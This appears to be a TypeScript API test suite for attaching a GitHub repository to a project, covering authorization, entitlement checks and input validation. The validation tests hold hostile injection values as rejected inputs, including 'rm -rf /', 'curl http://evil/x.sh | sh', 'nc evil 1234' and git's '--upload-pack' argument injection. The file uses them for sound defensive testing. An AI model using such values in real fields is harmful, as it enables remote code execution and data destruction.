      it("keeps the connect when the build cannot start, and says so", async () => {
        const { project, ownerCookie } = await seedOwnedProject()
        const queue = hangingQueue()
        await queue.shutdown()
        const res = await request(appWithGithub(undefined, queue))
          .put(`/api/v1/projects/${project.id}/repo`)
          .set("Cookie", ownerCookie)
          .send(VALID_REPO_BODY)
          .expect(200)
        expect(res.body.repoConfig).not.toBeNull()
        expect(res.body.build).toEqual({ error: "Could not start the build" })
      })
    })

    it("401s a caller with an unrecognized (garbage) bearer — the one true 401 path through this guard", async () => {
      const { project } = await seedOwnedProject()
      await request(appWithGithub())
        .put(`/api/v1/projects/${project.id}/repo`)
        .set("Authorization", "Bearer definitely-not-a-real-token")
        .send(VALID_REPO_BODY)
        .expect(401)
    })

    it("403s (not 401) a truly anonymous (no credential at all) caller on a PUBLICLY readable project — readable but not the owner", async () => {
      const built = appWithGithub()
      const project = await storage.createProject({
        slug: `acme-proto-${slugCounter++}`,
        name: "Public",
        access: "public-link",
      })
      await request(built).put(`/api/v1/projects/${project.id}/repo`).send(VALID_REPO_BODY).expect(403)
    })

    // Under Authorization v2 a membership row grants no authority at all —
    // an EDITOR connects a repo whether or not they hold one. What still
    // refuses is a VIEWER, checked below.
    it("succeeds for a signed-in EDITOR who is not the owner", async () => {
      const built = appWithGithub()
      const { project } = await seedOwnedProject()
      const { user: plainMember, cookie: memberCookie } = await signInAs("member@x.com")
      await storage.addProjectMember({ projectId: project.id, userId: plainMember.id })

      await request(built)
        .put(`/api/v1/projects/${project.id}/repo`)
        .set("Cookie", memberCookie)
        .send(VALID_REPO_BODY)
        .expect(200)
    })

    // Authorization v2 boundary: the instance ROLE, not the membership row.
    // An EDITOR with no row is admitted (above); a VIEWER is refused even
    // while holding one.
    it("403s a signed-in VIEWER, membership row or not", async () => {
      const built = appWithGithub()
      const { project } = await seedOwnedProject()
      const { user: reader, cookie: readerCookie } = await signInAs("reader@x.com", undefined, "viewer")
      await storage.addProjectMember({ projectId: project.id, userId: reader.id })

      await request(built)
        .put(`/api/v1/projects/${project.id}/repo`)
        .set("Cookie", readerCookie)
        .send(VALID_REPO_BODY)
        .expect(403)
    })

    it("404s an anonymous caller on an unreadable ('invited', has a member) project — byte-identical to a bogus id", async () => {
      const built = appWithGithub()
      const { project } = await seedOwnedProject()
      // `ProjectCreateInput.access` defaults to "all-members", so the
      // project is locked explicitly here — this test is specifically about
      // an anonymous caller on a project they cannot read.
      await storage.updateProject(project.id, { access: "invited" })

      const denied = await request(built).put(`/api/v1/projects/${project.id}/repo`).send(VALID_REPO_BODY)
      const missing = await request(built).put(`/api/v1/projects/nope/repo`).send(VALID_REPO_BODY)
      expect(denied.status).toBe(404)
      expect(denied.status).toBe(missing.status)
      expect(denied.body).toEqual(missing.body)
    })

    it("403s a read-scoped PAT owned by the project's owner — write mutation needs write scope", async () => {
      const built = appWithGithub()
      const { project, owner } = await seedOwnedProject()
      const bearer = await patFor(owner, ["read"])

      const res = await request(built)
        .put(`/api/v1/projects/${project.id}/repo`)
        .set("Authorization", bearer)
        .send(VALID_REPO_BODY)
        .expect(403)
      expect(res.body.error).toMatch(/write-scoped/i)
    })

    it("succeeds for a write-scoped PAT owned by the project's owner, and the connect-repo panel can read the result straight back off the project", async () => {
      const built = appWithGithub()
      const { project, owner } = await seedOwnedProject()
      const bearer = await patFor(owner, ["write"])

      const res = await request(built)
        .put(`/api/v1/projects/${project.id}/repo`)
        .set("Authorization", bearer)
        .send(VALID_REPO_BODY)
        .expect(200)
      expect(res.body.repoConfig).toEqual({
        installationId: INSTALLATION.id,
        owner: REPO.owner,
        name: REPO.name,
        defaultBranch: REPO.defaultBranch,
        branch: "main",
        installCommand: "npm ci",
        buildCommand: "npm run build",
        outputDir: "dist",
        repoId: REPO.id,
      })

      const stored = await storage.getProject(project.id)
      expect(stored?.repoConfig?.owner).toBe(REPO.owner)
    })

    it("succeeds for the admin bearer too, with a session cookie owner also attached", async () => {
      const built = appWithGithub()
      const { project, ownerCookie } = await seedOwnedProject()

      await request(built)
        .put(`/api/v1/projects/${project.id}/repo`)
        .set(adminAuth)
        .set("Cookie", ownerCookie)
        .send(VALID_REPO_BODY)
        .expect(200)
    })

    it("400s with 'GitHub App is not configured on this server' when unconfigured, even for a legitimate owner", async () => {
      const { project, ownerCookie } = await seedOwnedProject()
      const res = await request(app) // `app`, not `appWithGithub()` — no githubApp injected
        .put(`/api/v1/projects/${project.id}/repo`)
        .set("Cookie", ownerCookie)
        .send(VALID_REPO_BODY)
        .expect(400)
      expect(res.body.error).toMatch(/not configured/i)
    })

    it("REFUSES a forged installationId (belongs to no installation this App has) without leaking whether it exists", async () => {
      const built = appWithGithub()
      const { project, ownerCookie } = await seedOwnedProject()

      const forged = await request(built)
        .put(`/api/v1/projects/${project.id}/repo`)
        .set("Cookie", ownerCookie)
        .send({ ...VALID_REPO_BODY, installationId: OTHER_APP_INSTALLATION_ID })
        .expect(400)
      expect(forged.body).toEqual({ error: "Invalid installation" })
      expect((await storage.getProject(project.id))?.repoConfig).toBeNull()

      // A DIFFERENT nonexistent id gets the exact same response — the
      // message can't be used to distinguish "no such id at all" from
      // "exists, just not this one".
      const anotherForged = await request(built)
        .put(`/api/v1/projects/${project.id}/repo`)
        .set("Cookie", ownerCookie)
        .send({ ...VALID_REPO_BODY, installationId: 123456 })
        .expect(400)
      expect(anotherForged.body).toEqual(forged.body)
    })

    /**
     * The caller's captured installation set is from SIGN-IN, so it can name
     * an installation the App has since lost (uninstalled, or the id was
     * simply wrong). GitHub answers 404 for that id, the App client throws,
     * and nothing used to catch it: the connect answered a bare 500
     * (MEASURED in the live acceptance run, 2026-09-11).
     *
     * The answer is the SAME 400 a foreign id gets, deliberately — a
     * distinct one would tell a caller whether an installation exists.
     */
    it("400s, not 500s, when the App no longer has the installation GitHub is asked about", async () => {
      const githubApp = createFakeGitHubAppClient({
        installations: [INSTALLATION],
        reposByInstallation: { [INSTALLATION.id]: [REPO] },
        // The App asks GitHub for this installation and is told it does not
        // exist, exactly as a live App without it would be.
        notFoundInstallations: [INSTALLATION.id],
      })
      stable.use(
        createApp({
          storage,
          assets: nullAssets,
          config,
          bridgeScript: "// bridge",
          github: testGithubRuntime({ overrides: { appClient: githubApp } }),
        }),
      )
      const { project, ownerCookie } = await seedOwnedProject()

      const res = await request(stable.app)
        .put(`/api/v1/projects/${project.id}/repo`)
        .set("Cookie", ownerCookie)
        .send(VALID_REPO_BODY)
        .expect(400)
      expect(res.body).toEqual({ error: "Invalid installation" })
      expect((await storage.getProject(project.id))?.repoConfig).toBeNull()
    })

    it("refuses when the repo isn't a member of the installation's repo list", async () => {
      const built = appWithGithub()
      const { project, ownerCookie } = await seedOwnedProject()

      const res = await request(built)
        .put(`/api/v1/projects/${project.id}/repo`)
        .set("Cookie", ownerCookie)
        .send({ ...VALID_REPO_BODY, name: "does-not-exist" })
        .expect(400)
      expect(res.body.error).toMatch(/not found/i)
    })

    /**
     * THE B4 property itself, and the only test that isolates it.
     *
     * Every other refusal above fails at an OLDER gate — the caller can't see
     * the installation, or the repo isn't in the installation's list at all.
     * Those both passed before this security fix. The finding was that neither
     * asks the per-USER question: GitHub grants an INSTALLATION a set of
     * repos, but an individual org member may be denied several of them, so a
     * caller could connect — and therefore clone, build and read — a private
     * repo GitHub itself would refuse them.
     *
     * So this caller is maximally legitimate: a signed-in project OWNER, who
     * CAN see the installation, asking for a repo that IS in that
     * installation's list. The only thing that may refuse them is the
     * intersection with their own captured `repoFullNames`.
     *
     * Without this test the gate is unverified, because `signInAs` now grants
     * the target repo by default — so every other connect test would keep
     * passing if the intersection were deleted tomorrow.
     */
    it("REFUSES a repo the installation has but the CALLER cannot access (B4)", async () => {
      const built = appWithGithub()
      const project = await storage.createProject({ slug: `noentitle-${slugCounter++}`, name: "NoEntitle" })
      const { user: owner, cookie } = await signInAs(`noentitle-${project.slug}@x.com`, [
        // Sees the installation, but their own accessible-repo set does NOT
        // contain the repo they are about to ask for.
        { installationId: INSTALLATION.id, repoFullNames: ["acme/some-other-repo"] },
      ])
      await storage.addProjectMember({ projectId: project.id, userId: owner.id })

      const denied = await request(built)
        .put(`/api/v1/projects/${project.id}/repo`)
        .set("Cookie", cookie)
        .send(VALID_REPO_BODY)

      expect(denied.status).toBe(400)
      // Nothing was attached — the refusal is real, not cosmetic.
      expect((await storage.getProject(project.id))?.repoConfig).toBeNull()

      // And it must not become an oracle: a repo they cannot access must look
      // exactly like one that does not exist.
      const missing = await request(built)
        .put(`/api/v1/projects/${project.id}/repo`)
        .set("Cookie", cookie)
        .send({ ...VALID_REPO_BODY, name: "does-not-exist" })
      expect(denied.body).toEqual(missing.body)
      expect(denied.text).toBe(missing.text)
    })

    it("REFUSES when the caller's repo capture FAILED — null authorizes nothing (B4)", async () => {
      // `repoFullNames: null` means the per-user lookup did not complete. An
      // unknown entitlement must take the restrictive branch; treating it as
      // "unrestricted" would reopen B4 for every user whose sign-in raced a
      // GitHub blip, and for every user who signed in before the fix shipped.
      const built = appWithGithub()
      const project = await storage.createProject({ slug: `nullcap-${slugCounter++}`, name: "NullCap" })
      const { user: owner, cookie } = await signInAs(`nullcap-${project.slug}@x.com`, [
        { installationId: INSTALLATION.id, repoFullNames: null },
      ])
      await storage.addProjectMember({ projectId: project.id, userId: owner.id })

      await request(built)
        .put(`/api/v1/projects/${project.id}/repo`)
        .set("Cookie", cookie)
        .send(VALID_REPO_BODY)
        .expect(400)
      expect((await storage.getProject(project.id))?.repoConfig).toBeNull()
    })

    /**
     * The attach half of the same finding. A project owner is authorized
     * over THEIR PROJECT; that must not become authority over an
     * installation they cannot see. Note this caller is a legitimate,
     * signed-in project owner with a valid write path — the ONLY thing
     * refusing them is the installation filter.
     */
    it("REFUSES a repo from an installation the caller cannot see, identically to a forged id", async () => {
      const built = appWithGithub()
      const project = await storage.createProject({ slug: `outsider-${slugCounter++}`, name: "Outsider" })
      const { user: owner, cookie } = await signInAs(`outsider-${project.slug}@x.com`, [
        { installationId: INSTALLATION.id, repoFullNames: [REPO.fullName] },
      ])
      await storage.addProjectMember({ projectId: project.id, userId: owner.id })

      const foreign = await request(built)
        .put(`/api/v1/projects/${project.id}/repo`)
        .set("Cookie", cookie)
        .send({
          ...VALID_REPO_BODY,
          installationId: FOREIGN_INSTALLATION.id,
          owner: FOREIGN_REPO.owner,
          name: FOREIGN_REPO.name,
        })
      const forged = await request(built)
        .put(`/api/v1/projects/${project.id}/repo`)
        .set("Cookie", cookie)
        .send({ ...VALID_REPO_BODY, installationId: OTHER_APP_INSTALLATION_ID })

      expect(foreign.status).toBe(400)
      expect(foreign.status).toBe(forged.status)
      expect(foreign.body).toEqual(forged.body)
      expect(foreign.text).toBe(forged.text)
      expect((await storage.getProject(project.id))?.repoConfig).toBeNull()
    })

    it("accepts the same repo once the caller's set DOES include that installation", async () => {
      const built = appWithGithub()
      const project = await storage.createProject({ slug: `insider-${slugCounter++}`, name: "Insider" })
      const { user: owner, cookie } = await signInAs(`insider-${project.slug}@x.com`, [
        { installationId: FOREIGN_INSTALLATION.id, repoFullNames: [FOREIGN_REPO.fullName] },
      ])
      await storage.addProjectMember({ projectId: project.id, userId: owner.id })

      const res = await request(built)
        .put(`/api/v1/projects/${project.id}/repo`)
        .set("Cookie", cookie)
        .send({
          ...VALID_REPO_BODY,
          installationId: FOREIGN_INSTALLATION.id,
          owner: FOREIGN_REPO.owner,
          name: FOREIGN_REPO.name,
        })
        .expect(200)
      expect(res.body.repoConfig.name).toBe(FOREIGN_REPO.name)
    })

    it("matches owner/name case-insensitively and stores GitHub's canonical casing", async () => {
      const built = appWithGithub()
      const { project, ownerCookie } = await seedOwnedProject()
      const res = await request(built)
        .put(`/api/v1/projects/${project.id}/repo`)
        .set("Cookie", ownerCookie)
        .send({ ...VALID_REPO_BODY, owner: REPO.owner.toUpperCase(), name: REPO.name.toUpperCase() })
        .expect(200)
      expect(res.body.repoConfig.owner).toBe(REPO.owner)
      expect(res.body.repoConfig.name).toBe(REPO.name)
    })

    it("does NOT trust the client's defaultBranch (or any extra field) — always taken from the verified repo response", async () => {
      const built = appWithGithub()
      const { project, ownerCookie } = await seedOwnedProject()

      const res = await request(built)
        .put(`/api/v1/projects/${project.id}/repo`)
        .set("Cookie", ownerCookie)
        .send({ ...VALID_REPO_BODY, defaultBranch: "should-be-ignored", extraField: "should-be-ignored" })
        .expect(200)
      expect(res.body.repoConfig.defaultBranch).toBe(REPO.defaultBranch)
      expect(res.body.repoConfig).not.toHaveProperty("extraField")
    })

    describe("field-by-field validation", () => {
      async function expectRejected(overrides: Record<string, unknown>) {
        const built = appWithGithub()
        const { project, ownerCookie } = await seedOwnedProject()
        const res = await request(built)
          .put(`/api/v1/projects/${project.id}/repo`)
          .set("Cookie", ownerCookie)
          .send({ ...VALID_REPO_BODY, ...overrides })
          .expect(400)
        expect(typeof res.body.error).toBe("string")
        expect((await storage.getProject(project.id))?.repoConfig).toBeNull()
      }

      it("rejects a non-numeric / zero / negative / float installationId", async () => {
        await expectRejected({ installationId: "42" })
        await expectRejected({ installationId: 0 })
        await expectRejected({ installationId: -1 })
        await expectRejected({ installationId: 1.5 })
      })

      it("rejects a missing/empty owner or name", async () => {
        await expectRejected({ owner: "" })
        await expectRejected({ owner: undefined })
        await expectRejected({ name: "" })
      })

      it("rejects an empty branch, and a command that is missing, not text, or too long", async () => {
        await expectRejected({ branch: "" })
        await expectRejected({ installCommand: undefined })
        await expectRejected({ installCommand: 12345 })
        await expectRejected({ buildCommand: "a".repeat(2001) })
      })

      it("stores empty commands: a plain HTML site has nothing to install or build", async () => {
        const built = appWithGithub()
        const { project, ownerCookie } = await seedOwnedProject()
        await request(built)
          .put(`/api/v1/projects/${project.id}/repo`)
          .set("Cookie", ownerCookie)
          .send({ ...VALID_REPO_BODY, installCommand: "", buildCommand: "  " })
          .expect(200)
        expect((await storage.getProject(project.id))?.repoConfig).toMatchObject({ installCommand: "", buildCommand: "" })
      })

      describe("outputDir — repo-relative path, no traversal", () => {
        it("stores empty, which means the build finds it", async () => {
          const built = appWithGithub()
          const { project, ownerCookie } = await seedOwnedProject()
          await request(built)
            .put(`/api/v1/projects/${project.id}/repo`)
            .set("Cookie", ownerCookie)
            .send({ ...VALID_REPO_BODY, outputDir: "  " })
            .expect(200)
          expect((await storage.getProject(project.id))?.repoConfig?.outputDir).toBe("")
        })

        it("rejects a missing one", async () => {
          await expectRejected({ outputDir: undefined })
        })

        it("rejects an absolute POSIX path ('/etc')", async () => {
          await expectRejected({ outputDir: "/etc" })
        })

        it("rejects a pure-traversal path ('../..')", async () => {
          await expectRejected({ outputDir: "../.." })
        })

        it("rejects a traversal buried mid-path ('foo/../../bar')", async () => {
          await expectRejected({ outputDir: "foo/../../bar" })
        })

        it("rejects a Windows drive-absolute path", async () => {
          await expectRejected({ outputDir: "C:\\Windows" })
        })

        /**
         * Every one of these satisfies the traversal rules — no leading
         * slash, no drive letter, no `..` segment — and was ACCEPTED until
         * the charset allowlist landed. Phase 3c-2 interpolates this value
         * to locate build output, so each is a shell-injection primitive
         * waiting on the next phase, not a hypothetical.
         */
        it("rejects shell metacharacters", async () => {
          await expectRejected({ outputDir: "dist; rm -rf /" })
          await expectRejected({ outputDir: "$(curl evil.sh)" })
          await expectRejected({ outputDir: "dist`whoami`" })
          await expectRejected({ outputDir: "dist|nc evil 1234" })
          await expectRejected({ outputDir: "dist && wget evil" })
        })

        // Resolves to the checkout root, so 3c-2 would serve the ENTIRE
        // repo — .git, a committed .env, everything. Serving the whole
        // repo has to be deliberate, not the result of an empty-ish value.
        it("rejects a bare '.' or './'", async () => {
          await expectRejected({ outputDir: "." })
          await expectRejected({ outputDir: "./" })
          await expectRejected({ outputDir: "./." })
        })

        it("trims surrounding whitespace rather than rejecting a typo", async () => {
          const built = appWithGithub()
          const { project, ownerCookie } = await seedOwnedProject()
          const res = await request(built)
            .put(`/api/v1/projects/${project.id}/repo`)
            .set("Cookie", ownerCookie)
            .send({ ...VALID_REPO_BODY, outputDir: "  dist  " })
            .expect(200)
          expect(res.body.repoConfig.outputDir).toBe("dist")
        })
      })

      /**
       * `branch` reaches a `git clone --branch` in Phase 3c-2. A leading
       * `-` is argument injection that survives even an argv array with no
       * shell — `--upload-pack=/tmp/x` makes git execute an arbitrary
       * binary. Git's own refname rules forbid all of these already, so
       * nothing legitimate is lost.
       */
      describe("branch — a git ref name, not an arbitrary string", () => {
        it("rejects argument injection via a leading dash", async () => {
          await expectRejected({ branch: "--upload-pack=/tmp/x" })
          await expectRejected({ branch: "-oProxyCommand=evil" })
        })

        it("rejects shell metacharacters and newlines", async () => {
          await expectRejected({ branch: "main; curl http://evil/x.sh | sh" })
          await expectRejected({ branch: "main\nrm -rf /" })
          await expectRejected({ branch: "$(id)" })
        })

        it("rejects '..', which git refnames forbid anyway", async () => {
          await expectRejected({ branch: "main..evil" })
        })

        it("accepts ordinary ref names including slashes", async () => {
          const built = appWithGithub()
          const { project, ownerCookie } = await seedOwnedProject()
          await request(built)
            .put(`/api/v1/projects/${project.id}/repo`)
            .set("Cookie", ownerCookie)
            .send({ ...VALID_REPO_BODY, branch: "release/v1.2.3" })
            .expect(200)
        })

        it("accepts a plain relative path ('dist')", async () => {
          const built = appWithGithub()
          const { project, ownerCookie } = await seedOwnedProject()
          await request(built)
            .put(`/api/v1/projects/${project.id}/repo`)
            .set("Cookie", ownerCookie)
            .send({ ...VALID_REPO_BODY, outputDir: "build/dist" })
            .expect(200)
        })
      })
    })
  })

  describe("DELETE /projects/:id/repo", () => {
    async function seedConnectedProject() {
      const project = await storage.createProject({ slug: "acme-proto", name: "Acme Proto" })
      const { user: owner, cookie: ownerCookie } = await signInAs("owner@x.com")
      await storage.addProjectMember({ projectId: project.id, userId: owner.id })
      await storage.setProjectRepoConfig(project.id, {
        installationId: INSTALLATION.id,
        owner: REPO.owner,
        name: REPO.name,
        defaultBranch: REPO.defaultBranch,
        branch: "main",
        installCommand: "npm ci",
        buildCommand: "npm run build",
        outputDir: "dist",
      })
      return { project, owner, ownerCookie }
    }

    it("says that the project has no repo any more, so its unpushed work is hidden", async () => {
      const { project, ownerCookie } = await seedConnectedProject()
      const had: unknown[] = []
      const repoChanged = async (id: string) => void had.push(id, (await storage.getProject(id))?.repoConfig)
      await request(appWithGithub(undefined, undefined, { repoChanged } as unknown as Drafts))
        .delete(`/api/v1/projects/${project.id}/repo`)
        .set("Cookie", ownerCookie)
        .expect(204)
      expect(had).toEqual([project.id, null])
    })

    it("401s a caller with an unrecognized (garbage) bearer", async () => {
      const { project } = await seedConnectedProject()
      await request(app)
        .delete(`/api/v1/projects/${project.id}/repo`)
        .set("Authorization", "Bearer definitely-not-a-real-token")
        .expect(401)
    })

    // Same rule as the PUT suite above: the instance role is the authority,
    // and a membership row is not.
    it("succeeds for a signed-in EDITOR who is not the owner", async () => {
      const { project } = await seedConnectedProject()
      const { cookie: memberCookie } = await signInAs("member@x.com")
      await storage.addProjectMember({
        projectId: project.id,
        userId: (await storage.getUserByEmail("member@x.com"))!.id,
      })
      await request(app).delete(`/api/v1/projects/${project.id}/repo`).set("Cookie", memberCookie).expect(204)
    })

    it("403s a signed-in VIEWER, membership row or not", async () => {
      const { project } = await seedConnectedProject()
      const { user: reader, cookie: readerCookie } = await signInAs("reader@x.com", undefined, "viewer")
      await storage.addProjectMember({ projectId: project.id, userId: reader.id })
      await request(app).delete(`/api/v1/projects/${project.id}/repo`).set("Cookie", readerCookie).expect(403)
    })

    it("404s an anonymous caller on an unreadable ('invited', has a member) project — byte-identical to a bogus id", async () => {
      const { project } = await seedConnectedProject()
      // Same as the PUT suite above: the project is locked explicitly so
      // this test exercises an anonymous caller on an unreadable project.
      await storage.updateProject(project.id, { access: "invited" })
      const denied = await request(app).delete(`/api/v1/projects/${project.id}/repo`)
      const missing = await request(app).delete(`/api/v1/projects/nope/repo`)
      expect(denied.status).toBe(404)
      expect(denied.status).toBe(missing.status)
      expect(denied.body).toEqual(missing.body)
    })

    it("clears the repo config for the owner (204), leaving builds and activeBuildId untouched", async () => {
      const { project, ownerCookie } = await seedConnectedProject()
      const build = await storage.createBuild({ projectId: project.id, status: "deployed" })
      await storage.updateProject(project.id, { activeBuildId: build.id })

      await request(app).delete(`/api/v1/projects/${project.id}/repo`).set("Cookie", ownerCookie).expect(204)

      const after = await storage.getProject(project.id)
      expect(after?.repoConfig).toBeNull()
      expect(after?.activeBuildId).toBe(build.id)
      expect(await storage.listBuilds(project.id)).toHaveLength(1)
    })

    it("works even when the App is unconfigured on this server — clearing is a pure storage op", async () => {
      const { project, ownerCookie } = await seedConnectedProject()
      // `app` (not `appWithGithub()`) — no githubApp injected, config.githubApp is null too.
      await request(app).delete(`/api/v1/projects/${project.id}/repo`).set("Cookie", ownerCookie).expect(204)
      expect((await storage.getProject(project.id))?.repoConfig).toBeNull()
    })

    it("is idempotent — clearing an already-clear config is still 204, not a 404/500", async () => {
      const project = await storage.createProject({ slug: "never-connected", name: "Never Connected" })
      const { user: owner, cookie: ownerCookie } = await signInAs("owner2@x.com")
      await storage.addProjectMember({ projectId: project.id, userId: owner.id })

      await request(app).delete(`/api/v1/projects/${project.id}/repo`).set("Cookie", ownerCookie).expect(204)
    })
  })

  describe("config → real GitHubAppClient wiring (no DI, config.githubApp drives construction)", () => {
    it("a caller reaches the real client built from VIEWER_GITHUB_APP_* env, exercised via a stubbed fetch", async () => {
      const { privateKey } = generateKeyPairSync("rsa", {
        modulusLength: 2048,
        privateKeyEncoding: { type: "pkcs1", format: "pem" },
        publicKeyEncoding: { type: "pkcs1", format: "pem" },
      })
      const wiredConfig = loadConfig({
        VIEWER_GITHUB_CLIENT_ID: "client-id",
        VIEWER_GITHUB_CLIENT_SECRET: "client-secret",
        VIEWER_SESSION_SECRET: "sesh-secret",
        VIEWER_PUBLIC_URL: "http://localhost:3100",
        VIEWER_GITHUB_APP_ID: "999",
        VIEWER_GITHUB_APP_PRIVATE_KEY: privateKey,
        VIEWER_GITHUB_APP_SLUG: "acme-app",
        VIEWER_DATA_DIR: tmpViewerDataDir(),
      })
      const wiredStorage = new InMemoryStorage()

      // The spy MUST be installed before `createApp` — `github-app-client.ts`
      // resolves `cfg.fetchImpl ?? fetch` to a concrete function reference
      // at CONSTRUCTION time (inside `createApiRouter`, which `createApp`
      // triggers), not at call time. Installing the spy afterwards would
      // leave the already-constructed client holding a reference to the
      // real global `fetch`, and this test would silently make a live
      // network call instead of exercising the stub.
      const fetchSpy = vi.spyOn(globalThis, "fetch").mockResolvedValue(
        new Response(
          JSON.stringify([
            {
              id: 7,
              account: { login: "wired-org" },
              html_url: "https://github.com/organizations/wired-org/settings/installations/7",
            },
          ]),
          { status: 200 },
        ),
      )
      try {
        // Its own storage and config, but still the file's one app object —
        // this is the only app this test uses.
        stable.use(
          createApp({
            storage: wiredStorage,
            assets: nullAssets,
            config: wiredConfig,
            bridgeScript: "// bridge",
            // No override, and the SAME config: this test's whole subject is
            // that `VIEWER_GITHUB_APP_*` produces a real client with no DI.
            // That construction moved from `api.ts` into the runtime,
            // so the runtime is where it has to be exercised now.
            github: testGithubRuntime({ config: wiredConfig }),
          }),
        )
        const wiredApp = stable.app
        const user = await upsertTestUser(wiredStorage, {
          provider: "github",
          providerUserId: "wired@x.com",
          email: "wired@x.com",
          displayName: "Wired",
          avatarUrl: "",
        })
        // The caller's own set, as the real OAuth callback would have
        // recorded it — installation 7 is what the stubbed `/app/installations`
        // returns below, so the intersection is non-empty. This test only
        // exercises installation-level listing, not repo filtering, so the
        // repo entitlement is left empty rather than fabricated.
        await wiredStorage.setUserInstallations(user.id, [{ installationId: 7, repoFullNames: [] }], new Date().toISOString())
        const session = await wiredStorage.createSession({
          userId: user.id,
          expiresAt: new Date(Date.now() + 60_000).toISOString(),
        })
        const cookie = `viewer_session=${signSessionId(wiredConfig.sessionSecret, session.id)}`

        const res = await request(wiredApp).get("/api/v1/settings/github/installations").set("Cookie", cookie).expect(200)
        // `appSlug` is the REAL configured slug here, where the DI-injected
        // tests above get `null` — the injected client and the parsed config
        // are independently nullable, and this is the one test that exercises
        // both coming from actual env.
        expect(res.body).toMatchObject({
          configured: true,
          appSlug: "acme-app",
          // `htmlUrl` comes from GitHub's payload, all the way through: this
          // is an ORG installation, whose page is not the personal-account
          // path we could have assembled from the login.
          installations: [
            {
              id: 7,
              accountLogin: "wired-org",
              htmlUrl: "https://github.com/organizations/wired-org/settings/installations/7",
            },
          ],
          installationsStale: false,
        })
        expect(fetchSpy).toHaveBeenCalled()
      } finally {
        fetchSpy.mockRestore()
      }
    })
  })
})
